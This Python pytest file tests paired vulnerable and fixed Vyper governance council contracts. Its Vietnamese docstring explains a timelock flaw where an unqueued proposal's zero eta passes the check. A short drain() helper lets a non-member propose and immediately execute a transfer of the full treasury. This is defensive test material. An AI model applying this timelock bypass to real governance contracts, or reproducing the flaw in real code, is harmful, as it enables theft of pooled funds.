"""
Cặp governance/Council (.vy): đề xuất chưa queue có eta = 0 vượt qua kiểm tra timelock.
Bối cảnh: hội đồng 3 thành viên (deployer, alice, bob), ngưỡng 2; quỹ 100.000 USDC.
Kịch bản: attacker (không phải thành viên) đề xuất chuyển toàn bộ quỹ cho mình rồi execute ngay.
  Vuln : attacker nhận 100.000 USDC.
  Fixed: execute revert "not queued".
"""
import boa
import pytest

from tests.conftest import E18, load_dev

GROUP, EXT = "governance", ".vy"
TREASURY = 100_000 * E18
DAY = 86400


def setup_council(name, usdc, deployer, alice):
    bob = boa.env.generate_address("bob")
    council = load_dev(GROUP, name + EXT, usdc.address, [deployer, alice, bob], 2)
    usdc.mint(council.address, TREASURY)
    return council


@pytest.fixture(params=["Vuln_Council", "Fixed_Council"])
def council(request, usdc, deployer, alice):
    return setup_council(request.param, usdc, deployer, alice)


def test_normal_usage(council, usdc, deployer, alice, attacker):
    """Đề xuất → 2 thành viên duyệt → queue → chờ 2 ngày → execute; người ngoài không duyệt được."""
    pid = council.propose(alice, 1_000 * E18)
    with boa.env.prank(attacker), boa.reverts("only member"):
        council.approve(pid)
    with boa.reverts("not approved"):
        council.queue(pid)
    council.approve(pid)
    with boa.env.prank(alice):
        council.approve(pid)
    council.queue(pid)
    with boa.reverts("timelocked"):
        council.execute(pid)
    boa.env.time_travel(seconds=2 * DAY)
    council.execute(pid)
    assert usdc.balanceOf(alice) == 1_000 * E18
    with boa.reverts("executed"):
        council.execute(pid)


def drain(council, attacker):
    with boa.env.prank(attacker):
        pid = council.propose(attacker, TREASURY)
        council.execute(pid)


def test_exploit_vuln(usdc, deployer, alice, attacker):
    council = setup_council("Vuln_Council", usdc, deployer, alice)
    drain(council, attacker)
    assert usdc.balanceOf(attacker) == TREASURY


def test_exploit_fixed(usdc, deployer, alice, attacker):
    council = setup_council("Fixed_Council", usdc, deployer, alice)
    with boa.reverts("not queued"):
        drain(council, attacker)
    assert usdc.balanceOf(attacker) == 0
